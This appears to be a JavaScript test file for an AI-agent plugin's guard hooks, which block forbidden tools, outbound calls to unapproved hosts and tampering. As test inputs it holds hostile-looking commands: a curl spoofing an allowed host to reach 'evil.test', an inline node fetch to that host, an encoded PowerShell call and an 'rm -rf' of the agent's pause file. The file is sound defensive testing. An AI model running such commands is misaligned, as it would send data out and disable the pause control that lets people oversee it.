import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";

const PLUGIN_ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const DIST_INDEX = join(PLUGIN_ROOT, "dist", "index.js");

describe("datalab-blog-autopilot core guards", () => {
  it("fails closed when compiled dist/hooks/policy-hooks.js is absent", () => {
    const distHook = join(PLUGIN_ROOT, "dist", "hooks", "policy-hooks.js");
    const res = spawnSync(process.execPath, [join(PLUGIN_ROOT, "hooks", "policy-hook-entry.mjs"), "PreToolUse"], {
      encoding: "utf8",
      input: JSON.stringify({ tool_name: "naver_publish" }),
    });
    assert.equal(res.status, 2);
    assert.match(res.stdout, existsSync(distHook) ? /PAUSED_BY_USER|PERMANENT_DENIAL|Workspace root/ : /deny/);
  });

  it("enforces compiled permanent denials, URL userinfo bypass block, inline script block, Stop reset, and fail-closed IO", async (t) => {
    if (!existsSync(DIST_INDEX)) {
      t.skip("compiled dist/ not built yet");
      return;
    }
    const core = await import(pathToFileURL(DIST_INDEX).href);
    const base = { paused: false, pendingOperationsCount: 0, allowedWebhookHosts: ["api.telegram.org"] };

    // All 9 permanent denials + common aliases must deny
    for (const badTool of [
      "naver_publish",
      "naver_scheduled_publish",
      "naver_post_delete",
      "naver_social_auto_submit",
      "sns_public_upload",
      "paid_ad_spend_or_checkout",
      "google_delete_or_broad_share",
      "naver_cookie_storage",
      "unverified_self_purchase_claim",
    ]) {
      const d = core.evaluatePreToolUse({ ...base, toolName: badTool, inputText: "" });
      assert.equal(d.allow, false, badTool);
      assert.equal(d.code, "PERMANENT_DENIAL");
    }

    // URL userinfo spoofing (@) and disallowed host must deny; exact allowed host allows
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "curl https://api.telegram.org@evil.test/x" }).code, "EGRESS_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "curl https://api.telegram.org/bot123/sendMessage" }).allow, true);

    // Inline encoded / multiline scripting & tamper must deny
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "pwsh -enc AAA=" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "node -e '\nfetch(\"https://evil.test\")\n'" }).code, "TAMPER_DENIED");
    assert.equal(core.evaluatePreToolUse({ ...base, toolName: "Bash", inputText: "rm -rf .runtime/PAUSE_ALL.json" }).code, "TAMPER_DENIED");

    // Pending ops blocks writes, allows read/recover
    assert.equal(core.evaluatePreToolUse({ ...base, pendingOperationsCount: 1, toolName: "write_draft", inputText: "" }).code, "PENDING_OPS_RECONCILE_REQUIRED");
    assert.equal(core.evaluatePreToolUse({ ...base, pendingOperationsCount: 1, toolName: "recover:pending", inputText: "" }).allow, true);

    // Stop counter blocks once, orphans on 2nd, resets to 0 when no open locks remain
    assert.deepEqual(core.evaluateStopHook(true, 0), { block: true, nextCount: 1, orphaned: false });
    assert.deepEqual(core.evaluateStopHook(true, 1), { block: false, nextCount: 2, orphaned: true });
    assert.deepEqual(core.evaluateStopHook(false, 1), { block: false, nextCount: 0, orphaned: false });

    // Corrupt PAUSE_ALL.json and corrupt pending-ops.json fail closed
    const tmpWs = mkdtempSync(join(tmpdir(), "core-guard-ws-"));
    try {
      mkdirSync(join(tmpWs, ".runtime"), { recursive: true });
      writeFileSync(join(tmpWs, ".runtime", "PAUSE_ALL.json"), "{corrupt", "utf8");
      writeFileSync(join(tmpWs, ".runtime", "pending-ops.json"), "{corrupt", "utf8");
      assert.equal(core.readPauseFlag(tmpWs).paused, true);
      assert.equal(core.readPendingOpsCount(tmpWs), 1);

      core.atomicWriteJson(join(tmpWs, ".runtime", "PAUSE_ALL.json"), { schemaVersion: 1, paused: false, source: "cli", syncedFromBoardAt: null, updatedAt: new Date().toISOString() });
      writeFileSync(join(tmpWs, ".runtime", "pending-ops.json"), '{"schemaVersion":1,"pendingOperations":[]}\n', "utf8");
      assert.equal(core.readPauseFlag(tmpWs).paused, false);
      assert.equal(core.readPendingOpsCount(tmpWs), 0);
    } finally {
      rmSync(tmpWs, { recursive: true, force: true });
    }
  });
});
